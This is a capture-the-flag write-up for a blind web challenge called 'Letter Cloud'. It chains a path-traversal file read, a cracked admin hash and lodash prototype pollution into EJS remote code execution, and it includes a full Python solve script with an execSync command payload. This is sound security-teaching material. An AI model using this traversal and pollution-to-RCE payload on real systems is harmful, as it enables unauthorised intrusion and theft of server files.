## Letter Cloud  

<img src="images/chall.png" width=600>

This challenge involves a webpage that allows us to write and view letters.  

<img src="images/webpage.png" width=600>

The challenge description states that this is a blind web, and we are only provided with the challenge Dockerfile.  

<img src="images/desc.png" width=600>

Looking at the Dockerfile, we can see that the name of the flag file is randomised, hinting that we need to attain RCE somehow to read it.  

The Dockerfile also shows that this is a Node.js server compiled with TypeScript. This detail will come in handy later.  

```dockerfile
FROM node:20-alpine@sha256:c13b26e7e602ef2f1074aef304ce6e9b7dd284c419b35d89fcf3cc8e44a8def9

WORKDIR /app

COPY ./app .

RUN npm ci
RUN npm install -g typescript
RUN npm run build

RUN FLAG=$(cat /dev/urandom | tr -dc 'a-z' | fold -w 16 | head -n 1); mv /app/flag.txt /app/$FLAG.txt

EXPOSE 3000

CMD ["npm", "start"]
```

The index page source contains a reference to a `/v1/notice` endpoint, with a comment stating that we can supply a `filepath` URL parameter. This heavily hints towards a LFI vuln.  

```html
<!DOCTYPE html>
<html lang="en">
  <head>
    <meta charset="UTF-8" />
    <title>Save the Letter</title>
    <link rel="stylesheet" href="/styles.css" />
  </head>
  <body class="main">
    <div class="title_area">
      <h1>Letter Cloud</h1>
      <a href="/letter">편지 작성하러 가기</a>
      <div class="notice" id="notice">Loading...</div>
    </div>
    <script>
      async function loadNotice() {
        try {
          const res = await fetch("/v1/notice"); // ?filepath=notice.txt
          if (!res.ok) throw new Error("네트워크 에러");
          const data = await res.json();
          document.getElementById("notice").textContent =
            `서버공지: ${data.message}` || "공지사항이 없습니다.";
        } catch (e) {
          document.getElementById("notice").textContent =
            "공지사항을 불러오는 데 실패했습니다.";
        }
      }

      window.onload = loadNotice;
    </script>
  </body>
</html>
```

However, if we try visiting `/v1/notice?filepath=../../../etc/passwd`, we get this error message.  

<img src="images/error.png" width=600>

The error message implies that the fileread only failed because that specific version of the `/notice` API didn't support it.  

If we try `/v2/notice`, the LFI works this time.  

<img src="images/lfi.png" width=600>

Leaking `../../proc/self/cmdline` shows that the server is started with `node ./dist/index.js`.  

<img src="images/appname.png" width=600>

Since we know that the server source is compiled with TypeScript, we can leak `../../app/dist/index.js` to obtain the actual server source.  

In the first few lines, we can see that the server imports `ejs` and `lodash`, which is already a huge red flag as old versions of lodash are known for a prototype pollution CVE, which is a pre-requisite to a separate EJS RCE CVE.  

Another important detail is that on startup, the server creates an admin letter with the password hash `a55d7034253724878b548a3dd92e8b31510a47f3abc31ad3c953278d7027aaa4`.  

```js
"use strict";
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
const express_1 = __importDefault(require("express"));
const fs_1 = __importDefault(require("fs"));
const lodash_1 = __importDefault(require("lodash"));
const utilities_1 = require("./utilities");
const app = (0, express_1.default)();
app.set('view engine', 'ejs');
app.use(express_1.default.static('static'));
app.use(express_1.default.json());
app.use(express_1.default.urlencoded({ extended: true }));
const userDB = {};
initialize();
app.get('/', (req, res) => {
    return res.render('index');
});
app.get('/v1/notice', (req, res) => {
    let filepath;
    if (!req.query.filepath) {
        filepath = 'notice.txt';
    }
    else {
        filepath = String(req.query.filepath);
    }
    if (filepath.includes('/') || !filepath.endsWith('.txt') || !filepath.includes('notice')) {
        return res.status(500).send('This version of API does not allow this action');
    }
    try {
        const file = fs_1.default.readFileSync(`./db/${filepath}`, 'utf8');
        return res.json({ message: file });
    }
    catch (_a) {
        return res.status(500).send('This version of API does not allow this action');
    }
});
app.get('/v2/notice', (req, res) => {
    const filepath = String(req.query.filepath);
    try {
        const file = fs_1.default.readFileSync(`./db/${filepath}`, 'utf8');
        return res.json({ message: file });
    }
    catch (_a) {
        return res.status(500).send('path err');
    }
});
app.get('/letter/:id', (req, res) => {
    const letterIdx = req.params.id;
    const userId = String(req.query.userId);
    const password = String(req.query.pw);
    console.log(letterIdx);
    const letter = (0, utilities_1.findLetterByIdx)(letterIdx);
    if (!letter)
        return res.status(500).json({ message: 'Cannot find letter' });
    if (!(0, utilities_1.checkAccount)(userId, password, letter.hashedPw)) {
        return res.status(500).json({ message: 'Incorrect Account info' });
    }
    return res.render('letter', { content: letter.content });
});
app.get('/letter', (req, res) => {
    return res.render('write');
});
app.post('/v1/letter', (req, res) => {
    const userId = String(req.body.userId);
    const password = String(req.body.pw);
    const content = String(req.body.content);
    if (userId.includes('admin')) {
        return res.status(500).json({ message: 'Not allowed userId' });
    }
    const letterIdx = Object.keys(userDB).length + 1;
    userDB[letterIdx] = {
        userId,
        hashedPw: (0, utilities_1.hashPw)(password),
        content,
        letterIdx
    };
    fs_1.default.writeFileSync('./db/letters.json', JSON.stringify(userDB), 'utf8');
    return res.redirect(`/letter/${letterIdx}?userId=${userId}&pw=${password}`);
});
app.post('/v1/modify_letter', (req, res) => {
    const userId = String(req.body.userId);
    const password = String(req.body.pw);
    const key = String(req.body.key);
    const value = String(req.body.value);
    const letter = (0, utilities_1.findLetterByUserId)(userId);
    if (!letter)
        return res.status(500).json({ message: 'Cannot find letter' });
    if (!(0, utilities_1.checkAccount)(userId, password, letter.hashedPw)) {
        return res.status(500).json({ message: 'Incorrect Account info' });
    }
    if (letter.userId == userId && letter.userId == 'admin') {
        lodash_1.default.set(userDB[letter.letterIdx], key, value);
        fs_1.default.writeFileSync('./db/letters.json', JSON.stringify(userDB), 'utf8');
        return res.json({ success: true });
    }
    else {
        return res.status(500).json({ success: false, message: '수정 기능은 admin만 사용가능해요' });
    }
});
app.listen(3000);
function initialize() {
    userDB[1] = {
        userId: 'admin',
        hashedPw: 'a55d7034253724878b548a3dd92e8b31510a47f3abc31ad3c953278d7027aaa4',
        letterIdx: 1,
        content: 'admin post~'
    };
    if (fs_1.default.existsSync('./db'))
        fs_1.default.rmSync('./db', { recursive: true });
    fs_1.default.mkdirSync('./db');
    fs_1.default.writeFileSync('./db/letters.json', JSON.stringify(userDB), 'utf8');
    fs_1.default.writeFileSync('./db/notice.txt', '해킹하지 마세요', 'utf8');
}
```

Leaking `../../app/package.json` confirms our suspicions, as `lodash@4.7.15` and `ejs@3.1.10` are installed, with both versions having the aforementioned CVEs.  

```json
{
  "name": "app",
  "version": "1.0.0",
  "description": "",
  "main": "index.js",
  "scripts": {
    "start": "node ./dist/index.js",
    "build": "tsc"
  },
  "author": "nullbyte_",
  "license": "ISC",
  "devDependencies": {
    "@types/node": "^24.1.0",
    "typescript": "^5.8.3"
  },
  "dependencies": {
    "ejs": "^3.1.10",
    "express": "^4.18.2",
    "lodash": "^4.17.15"
  }
}
```

Looking at `/v1/modify_letter`, we can spot the sink we need. If we supply the correct admin user ID and password, lodash `set()` is called with a user-supplied key and value, giving us prototype pollution.  

```js
app.post('/v1/modify_letter', (req, res) => {
    const userId = String(req.body.userId);
    const password = String(req.body.pw);
    const key = String(req.body.key);
    const value = String(req.body.value);
    const letter = (0, utilities_1.findLetterByUserId)(userId);
    if (!letter)
        return res.status(500).json({ message: 'Cannot find letter' });
    if (!(0, utilities_1.checkAccount)(userId, password, letter.hashedPw)) {
        return res.status(500).json({ message: 'Incorrect Account info' });
    }
    if (letter.userId == userId && letter.userId == 'admin') {
        lodash_1.default.set(userDB[letter.letterIdx], key, value);
        fs_1.default.writeFileSync('./db/letters.json', JSON.stringify(userDB), 'utf8');
        return res.json({ success: true });
    }
    else {
        return res.status(500).json({ success: false, message: '수정 기능은 admin만 사용가능해요' });
    }
});
```

We can use [crackstation.net](https://crackstation.net/) to crack the admin hash, giving us `realadmin` as the admin password.  

<img src="images/password.png" width=600>

Now that we have the admin credentials, we just need to chain the prototype pollution in `/v1/modify_letter` to RCE in EJS, allowing us to read the flag.  

Below is my full solve script for this challenge.  

```python
import requests
import re

url = 'http://host3.dreamhack.games:12028/'
s = requests.Session()

# lfi
def lfi(path):
    res = s.get(f'{url}/v2/notice', params={
        'filepath': path
    })

    return res.json()['message']

# print(lfi('../../proc/self/cmdline'))
# print(lfi('../../app/dist/index.js'))
# print(lfi('../../app/package.json'))

# prototype pollution
def pollute(key, value):
    res = s.post(f'{url}/v1/modify_letter', data={
        'userId': 'admin',
        'pw': 'realadmin',
        'key': key,
        'value': value
    })

    assert res.status_code == 200
    print(f"> Polluted {key} -> {value}")

cmd = "grep -rlF 'null{' /app 2>/dev/null | xargs cat"
payload = f"1; return process.mainModule.require('child_process').execSync(`{cmd}`).toString()"

pollute('__proto__.settings[view options].client', 1)
pollute('__proto__.settings[view options].escapeFunction', payload)

# trigger rce
res = s.get(url)

flag = re.findall(r'null{.+?}', res.text)[0].strip()
print("Flag:", flag)
```

Flag: `null{n0w_u_aRe_reA1w0rld_ma3ter!}`